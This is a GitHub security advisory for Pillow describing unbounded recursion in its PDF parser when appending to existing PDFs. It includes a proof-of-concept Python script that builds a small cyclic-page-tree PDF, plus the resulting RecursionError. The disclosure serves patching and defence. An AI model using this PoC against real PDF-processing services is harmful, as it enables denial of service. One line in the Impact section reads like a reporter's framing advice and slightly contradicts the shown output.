---
id: "ghsa-p4wg-p73j-c528"
title: "GHSA-p4wg-p73j-c528: Pillow: Unbounded recursion parsing a PDF page tree or trailer chain (incomplete fix for CVE-2026-42310)"
aliases:
  - "GHSA-p4wg-p73j-c528"
  - "CVE-2026-112895"
order: 79738979
ghsa:
  id: "GHSA-p4wg-p73j-c528"
  severity: "HIGH"
  published: "2026-10-20T20:50:49Z"
  modified: "2026-10-20T20:50:49Z"
  ecosystems:
    - "PyPI"
  packages:
    - "pillow"
  cwes:
    - "CWE-674"
---

# GHSA-p4wg-p73j-c528: Pillow: Unbounded recursion parsing a PDF page tree or trailer chain (incomplete fix for CVE-2026-42310)

| Field | Value |
| --- | --- |
| Advisory | GHSA-p4wg-p73j-c528 |
| Aliases | CVE-2026-112895 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-674](https://cwe.mitre.org/data/definitions/674.html) |
| Published | 2026-10-20T20:50:49Z |
| Modified | 2026-10-20T20:50:49Z |
| Reviewed by GitHub | 2026-10-20T20:50:49Z |
| Published by NVD | 2026-10-19T22:17:09Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | pillow | introduced 5.1.0, fixed 13.0.0 |  |

## Details

##### Summary
When an application appends to an existing PDF with `Image.save(..., format="PDF", append=True)`, Pillow parses that file with `PdfParser`. Two recursive parsers have no effective bound. `linearize_page_tree` follows `/Kids` with no visited set or depth limit, so a cyclic or duplicated page tree recurses without end. `read_prev_trailer` rejects only an exactly repeated `/Prev` offset, so a long chain of unique offsets still recurses. The trailer-loop guard added for CVE-2026-42310 does not cover either case.

##### Details
`linearize_page_tree` recurses on `/Kids` with no cycle or depth check:

- `src/PIL/PdfParser.py:1078-1092`

`read_prev_trailer` catches only a repeated offset:

- `src/PIL/PdfParser.py:697-720` (the `processed_offsets` check at `:714-718` is the CVE-2026-42310 fix; a unique-offset chain slips past it)

##### PoC
```python
from PIL import PdfParser

# A page tree whose /Pages nodes reference each other in a cycle (2 -> 3 -> 2).
objs = {
    1: b"<< /Type /Catalog /Pages 2 0 R >>",
    2: b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    3: b"<< /Type /Pages /Kids [2 0 R] /Count 1 >>",
}
buf = bytearray(b"%PDF-1.4\n")
off = {}
for oid in (1, 2, 3):
    off[oid] = len(buf)
    buf += b"%d 0 obj\n" % oid + objs[oid] + b"\nendobj\n"
xref = len(buf)
buf += b"xref\n0 4\n0000000000 65535 f \n"
buf += b"".join(b"%010d 00000 n \n" % off[o] for o in (1, 2, 3))
buf += b"trailer\n<< /Root 1 0 R /Size 4 >>\nstartxref\n%d\n%%%%EOF\n" % xref
open("poc.pdf", "wb").write(buf)

PdfParser.PdfParser("poc.pdf", mode="r+b")   # append=True parses the existing file the same way
```

Run it:
```
$ python 11_poc.py
RecursionError: maximum recursion depth exceeded
```

The 315-byte file triggers the recursion on parse. A duplicated (non-cyclic) `/Kids` tree instead produces super-linear CPU and memory work, and a long unique-offset `/Prev` chain triggers the trailer-side recursion.

##### Impact
A service that appends to user-supplied PDFs, for example a stamping or watermarking pipeline, can be driven into uncaught recursion or heavy CPU and memory use before any image is written. Follow-up to CVE-2026-42310. Since Pillow's policy discourages filing plain Python exceptions as denial of service, lead with the cyclic-tree case, which burns CPU and memory rather than only raising `RecursionError`. The fix is a visited set plus a depth limit in both parsers.

## References

- WEB: <https://github.com/python-pillow/Pillow/security/advisories/GHSA-p4wg-p73j-c528>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-112895>
- WEB: <https://github.com/python-pillow/Pillow/commit/e2ae7eacad6de68c37eb28b633a97bebacf2c5bf>
- PACKAGE: <https://github.com/python-pillow/Pillow>
- WEB: <https://github.com/python-pillow/Pillow/releases/tag/13.0.0>
